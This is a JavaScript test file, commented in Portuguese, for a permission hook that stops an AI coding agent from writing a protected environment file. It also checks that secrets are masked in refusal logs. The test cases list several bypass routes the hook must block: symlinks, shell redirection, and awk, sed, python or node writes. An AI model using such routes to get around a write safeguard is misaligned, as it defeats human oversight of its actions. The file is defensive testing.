    for (const cmd of [`python3 -c "open('${rel('ambientes.json')}','w').write('x')"`, `node -e "require('fs').writeFileSync('${abs('preview.json')}','x')"`, `awk '{print > "${rel('navegador.json')}"}' a`, `sed -n 'w ${rel('ambientes.json')}' a`])
      barrar(`ficha ${nivel}: ${cmd}`, bash(cmd), ctx)
    // o link JÁ existente: o hook manda o `realpath` e o envelope o julga como a ficha
    barrar(`ficha ${nivel}: Write por um link que já existe (realpath)`, ['Write', { file_path: `${pasta}/atalho.json`, content: 'x' }], { ...ctx, caminhosReais: [abs('ambientes.json')] })
    barrar(`ficha ${nivel}: redirecionamento por um link que já existe (realpath)`, bash('echo x > atalho/ambientes.json'), { ...ctx, caminhosReais: [abs('ambientes.json')] })
    // todo papel é barrado: o `documentar` do fim de atividade, o revisor/observador e o dev
    barrar(`ficha ${nivel}: o documentar (papel documentacao) também não`, ['Write', { file_path: abs('ambientes.json'), content: 'x' }], { ...ctx, papel: 'documentacao' })
    barrar(`ficha ${nivel}: a fase comum (com .IA protegida) também não`, ['Write', { file_path: abs('ambientes.json'), content: 'x' }], { ...ctx, protegerIA: [`${pasta}/${amb.replace('/environment', '')}`] })
    barrar(`ficha ${nivel}: sessão de revisão (hook usa somenteLeitura:false, o envelope também)`, bash(`echo x > ${rel('preview.json')}`), { ...ctx, somenteLeitura: true, papel: 'observador' })

    // LER e o resto da pasta continuam como sempre
    for (const cmd of [`cat ${rel('ambientes.json')}`, `cat ${abs('preview.json')}`, `jq .teste05 ${rel('ambientes.json')}`, `grep -n host ${rel('ambientes.json')}`, `head -5 ${rel('navegador.json')}`, `sed -n 1,5p ${rel('ambientes.json')}`,
      `git diff -- ${rel('ambientes.json')}`, `git log -p -- ${rel('preview.json')}`, `ls ${amb}`, `ls -la ${amb}/`, `cp ${rel('ambientes.json')} ${pasta}/provas/copia.json`, `diff ${rel('ambientes.json')} ${rel('preview.json')}`,
      `cd ${amb} && cat ambientes.json`, `python3 -c "import json;print(json.load(open('${rel('ambientes.json')}')))"`, `wc -c ${rel('navegador.json')}`])
      CASOS.push([`ficha ${nivel}: ler segue livre — ${cmd}`, bash(cmd), 'liberar', ctx])
    // o vizinho comum (`ambiente.md`, `rascunho/`) segue editável
    CASOS.push([`ficha ${nivel}: Write em ambiente.md segue`, ['Write', { file_path: abs('ambiente.md'), content: 'x' }], 'copia', ctx])
    CASOS.push([`ficha ${nivel}: Edit em ambiente.md segue`, ['Edit', { file_path: rel('ambiente.md'), old_string: 'a', new_string: 'b' }], 'copia', ctx])
    CASOS.push([`ficha ${nivel}: redirecionar para ambiente.md segue`, bash(`echo x > ${rel('ambiente.md')}`), 'copia', ctx])
    CASOS.push([`ficha ${nivel}: sed -i no ambiente.md segue`, bash(`sed -i s/a/b/ ${rel('ambiente.md')}`), 'liberar', ctx])
    CASOS.push([`ficha ${nivel}: cp para ambiente.md segue`, bash(`cp a.md ${rel('ambiente.md')}`), 'liberar', ctx])
    CASOS.push([`ficha ${nivel}: nome parecido (ambientes.json.md) segue`, ['Write', { file_path: abs('ambientes.json.md'), content: 'x' }], 'copia', ctx])
    CASOS.push([`ficha ${nivel}: ambientes.json fora de environment/ segue`, ['Write', { file_path: `${pasta}/src/ambientes.json`, content: 'x' }], 'copia', ctx])
    CASOS.push([`ficha ${nivel}: Write por link que já existe, mas que NÃO dá na ficha, segue`, ['Write', { file_path: `${pasta}/atalho.md`, content: 'x' }], 'copia', { ...ctx, caminhosReais: [abs('ambiente.md')] }])
    CASOS.push([`ficha ${nivel}: ler por um link que dá na ficha segue`, bash('cat atalho.json'), 'liberar', { ...ctx, caminhosReais: [abs('ambientes.json')] }])
    // a única exceção: a fase de documentação do onboarding
    CASOS.push([`ficha ${nivel}: a fase de documentação do onboarding escreve o ambientes.json`, ['Write', { file_path: abs('ambientes.json'), content: 'x' }], 'copia', { ...ctx, liberarFicha: true }])
    CASOS.push([`ficha ${nivel}: a fase de documentação do onboarding, por Bash`, bash(`echo x > ${rel('ambientes.json')}`), 'copia', { ...ctx, liberarFicha: true }])
  }
  // o `preview.json` VIVO da pasta da atividade (rotas gravadas pela plataforma) não é a ficha
  CASOS.push(['ficha: o preview.json vivo da atividade não é a ficha', ['Write', { file_path: '/home/jean/atividades/x/preview.json', content: '{}' }], 'copia', { cwd: '/home/jean/projetos/dkt' }])
  // a frase de recusa diz a verdade
  CASOS.push(['ficha: a frase diz quem altera e onde', ['Write', { file_path: '/home/jean/projetos/dkt/docs/.IA/environment/ambientes.json', content: 'x' }], 'quem altera e o Jean, na web (Configuracao)', { cwd: '/home/jean/projetos/dkt' }])
}

let falhou = 0
for (const [rotulo, [ferramenta, entrada], esperado, ctxExtra] of CASOS) {
  const d = decidir(ferramenta, entrada, { raiz: RAIZ, ...ctxExtra })
  const ok =
    esperado === 'liberar'
      ? d.acao === 'liberar'
      : esperado === 'copia'
        ? d.acao === 'liberar-com-copia'
        : typeof esperado === 'object'
          ? d.acao === 'estacionar' && (d.tipo ?? 'piso') === esperado.tipo && (!esperado.dica || semAcento(d.dica ?? '').includes(esperado.dica))
          : d.acao === 'estacionar' && semAcento(d.motivo).includes(esperado)
  if (!ok) {
    falhou++
    console.log(
      `FALHOU  ${rotulo}\n        esperado: ${esperado}\n        veio: ${JSON.stringify(d)}`
    )
  }
}

// 21/11: o que o evento `permissao-decidida` guarda do que foi recusado (`registroDaRecusa`): o comando, mascarado e cortado, ou o caminho.
// Cada item: [rotulo, ferramenta/entrada, acao, esperado (função que julga o retorno)].
const REGISTRO = [
  ['registro: comando recusado vai inteiro (espaços colapsados)', { command: 'cat   a.txt\n  > /etc/x' }, 'estacionar', (r) => r.comando === 'cat a.txt > /etc/x'],
  ['registro: liberar não guarda nada', { command: 'ls' }, 'liberar', (r) => Object.keys(r).length === 0],
  ['registro: liberar com cópia não guarda nada', { command: 'rm a' }, 'liberar-com-copia', (r) => Object.keys(r).length === 0],
  ['registro: corta em 600', { command: 'echo ' + 'a'.repeat(900) }, 'estacionar', (r) => r.comando.length === 600],
  ['registro: codigo=', { command: 'curl "https://x.test/cb?codigo=abc123&y=1"' }, 'estacionar', (r) => !r.comando.includes('abc123') && r.comando.includes('codigo=***')],
  ['registro: token=', { command: 'TOKEN=zzz9 curl x; token=segredo123 ls' }, 'estacionar', (r) => !r.comando.includes('segredo123') && !r.comando.includes('zzz9')],
  ['registro: senha= e password=', { command: 'x --senha=s3nh4 --password hunter2 password=p4ss' }, 'estacionar', (r) => !/s3nh4|hunter2|p4ss/.test(r.comando)],
  ['registro: cabeçalho Authorization', { command: `curl -H "Authorization: Bearer abc.def-ghi" https://x.test` }, 'estacionar', (r) => !r.comando.includes('abc.def') && r.comando.includes('https://x.test')],
  ['registro: segredo no fim do corte não escapa', { command: 'echo ' + 'a'.repeat(590) + ' token=SEGREDOLONGO123' }, 'estacionar', (r) => !r.comando.includes('SEGREDO')],
  ['registro: Write guarda o caminho', { file_path: '/home/jean/x/.env', content: 'SEGREDO=1' }, 'estacionar', (r) => r.caminho === '/home/jean/x/.env' && !('comando' in r)],
  ['registro: sem comando nem caminho', {}, 'estacionar', (r) => Object.keys(r).length === 0]
]
for (const [rotulo, entrada, acao, julga] of REGISTRO) {
  const r = registroDaRecusa(entrada, acao)
  if (!julga(r)) {
    falhou++
    console.log(`FALHOU  ${rotulo}\n        veio: ${JSON.stringify(r)}`)
  }
}
// Dez/2026 — a COSTURA da ficha com o hook de verdade: `ponte-trabalho.mjs` real, o bundle real e um SDK falso que dispara o `PreToolUse`
// com link de arquivo e de pasta existentes no disco (o envelope não toca o disco; quem manda o `realpath` é o hook).
// Cada item: [rótulo, ferramenta, entrada, nega no dev?]. Na fase de documentação do onboarding nada disto é negado; no `documentar`, tudo igual ao dev (e o
// `ambiente.md`, que o dev edita, o `documentar` já não escrevia: `ehDocumentacao` deixa `environment/` de fora).
let costuraTotal = 0
if (!bundle) {
  const tmp = mkdtempSync(join(tmpdir(), 'ficha-hook-'))
  try {
    const proj = join(tmp, 'projeto')
    const amb = join(proj, 'docs', '.IA', 'environment')
    mkdirSync(amb, { recursive: true })
    writeFileSync(join(amb, 'ambientes.json'), '{}\n')
    symlinkSync(join(amb, 'ambientes.json'), join(proj, 'atalho.json'))
    symlinkSync(amb, join(proj, 'ambdir'))
    symlinkSync(join(amb, 'ambiente.md'), join(proj, 'atalho.md'))
    const ponte = join(tmp, 'ponte')
    mkdirSync(join(ponte, 'node_modules', '@anthropic-ai', 'claude-agent-sdk'), { recursive: true })
    for (const f of ['ponte-trabalho.mjs', 'ferramentas-negadas.mjs', 'custo-da-sessao.mjs', 'sem-atribuicao.mjs', 'provas-e-conteineres.mjs', 'envelope.bundle.mjs']) copyFileSync(join('ponte', f), join(ponte, f))
    writeFileSync(join(ponte, 'node_modules', '@anthropic-ai', 'claude-agent-sdk', 'package.json'), JSON.stringify({ name: '@anthropic-ai/claude-agent-sdk', type: 'module', main: 'index.js' }))
    // O SDK falso: roda os hooks de `PreToolUse` na ordem em que a ponte os registrou (o primeiro `deny` vence) e devolve as decisões no resultado.
    writeFileSync(
      join(ponte, 'node_modules', '@anthropic-ai', 'claude-agent-sdk', 'index.js'),
      `export function query({ options }) {
  return {
    interrupt: async () => {},
    async *[Symbol.asyncIterator]() {
      yield { type: 'system', subtype: 'init', session_id: 's-falsa', model: 'modelo-falso' }
      const decisoes = []
      for (const [tool_name, tool_input] of JSON.parse(process.env.CHAMADAS_DO_TESTE)) {
        let negou = false
        for (const h of options.hooks.PreToolUse[0].hooks) {
          const r = await h({ hook_event_name: 'PreToolUse', tool_name, tool_input, cwd: process.cwd() })
          if (r?.hookSpecificOutput?.permissionDecision === 'deny') { negou = true; break }
        }
        decisoes.push(negou)
      }
      yield { type: 'result', subtype: 'success', result: JSON.stringify(decisoes), total_cost_usd: 0, session_id: 's-falsa' }
    }
  }
}
`
    )
    const CHAMADAS = [
      ['Write por link de arquivo que já existe', 'Write', { file_path: join(proj, 'atalho.json'), content: 'x' }, true],
      ['Write por link de pasta (arquivo que ainda não existe)', 'Write', { file_path: join(proj, 'ambdir', 'preview.json'), content: 'x' }, true],
      ['Edit por link de pasta, caminho relativo', 'Edit', { file_path: 'ambdir/ambientes.json', old_string: 'a', new_string: 'b' }, true],
      ['redirecionamento por link de arquivo', 'Bash', { command: 'echo x > atalho.json' }, true],
      ['sed -i por link de pasta', 'Bash', { command: 'sed -i s/a/b/ ambdir/ambientes.json' }, true],
      ['redirecionamento direto, sem link', 'Bash', { command: 'echo x > docs/.IA/environment/ambientes.json' }, true],
      ['ler por link de arquivo segue', 'Bash', { command: 'cat atalho.json' }, false],
      ['ler por link de pasta segue (Read)', 'Read', { file_path: join(proj, 'ambdir', 'ambientes.json') }, false],
      ['Write no ambiente.md segue', 'Write', { file_path: join(amb, 'ambiente.md'), content: 'x' }, false],
      ['Write por link que NÃO dá na ficha segue', 'Write', { file_path: join(proj, 'atalho.md'), content: 'x' }, false]
    ]
    const rodar = (pedidoExtra) =>
      new Promise((resolvePromise, rejeita) => {
        const proc = spawn('node', [join(ponte, 'ponte-trabalho.mjs'), 'modelo-falso', '', tmp], { cwd: proj, env: { ...process.env, CHAMADAS_DO_TESTE: JSON.stringify(CHAMADAS.map(([, t, i]) => [t, i])) }, stdio: ['pipe', 'pipe', 'inherit'] })
        let buffer = ''
        let resultado = null
        proc.stdout.on('data', (d) => {
          buffer += d
          let i
          while ((i = buffer.indexOf('\n')) >= 0) {
            const linha = buffer.slice(0, i)
            buffer = buffer.slice(i + 1)
            try {
              const e = JSON.parse(linha)
              if (e.event === 'turno-fim') resultado = e.resultado
              if (e.event === 'erro') rejeita(new Error(e.mensagem))
            } catch {
              // ruído
            }
          }
        })
        proc.on('error', rejeita)
        proc.on('exit', () => resolvePromise(resultado))
        proc.stdin.end(`${JSON.stringify({ cmd: 'iniciar', pedidoBase64: Buffer.from('x').toString('base64'), ...pedidoExtra })}\n`)
        setTimeout(() => (proc.kill(), rejeita(new Error('a ponte falsa não terminou em 60 s'))), 60_000)
      })
    const cenarios = [
      ['dev (fase comum)', {}, (nega) => nega],
      ['documentar do fim de atividade (papel documentacao)', { papel: 'documentacao', adrsExistentes: [] }, (nega, rotulo) => nega || rotulo.startsWith('Write no ambiente.md')],
      ['fase de documentação do onboarding (adrsExistentes sem papel)', { adrsExistentes: [] }, () => false]
    ]
    for (const [nome, extra, esperadoDe] of cenarios) {
      let decisoes = null
      try {
        decisoes = JSON.parse(await rodar(extra))
      } catch (err) {
        falhou++
        console.log(`FALHOU  costura do hook (${nome}): ${String(err?.message ?? err)}`)
        continue
      }
      for (const [k, [rotulo, , , nega]] of CHAMADAS.entries()) {
        costuraTotal++
        if (decisoes?.[k] !== esperadoDe(nega, rotulo)) {
          falhou++
          console.log(`FALHOU  costura do hook, ${nome}: ${rotulo}\n        esperado negar=${esperadoDe(nega, rotulo)}, veio ${decisoes?.[k]}`)
        }
      }
    }
  } finally {
    rmSync(tmp, { recursive: true, force: true })
  }
}

const TOTAL = CASOS.length + REGISTRO.length + costuraTotal

/** Os motivos tem acento e o console do Windows nem sempre; comparar sem. */
function semAcento(t) {
  return t.normalize('NFD').replace(/[̀-ͯ]/g, '')
}

console.log(`${TOTAL - falhou}/${TOTAL} casos passaram`)
if (falhou) process.exit(1)
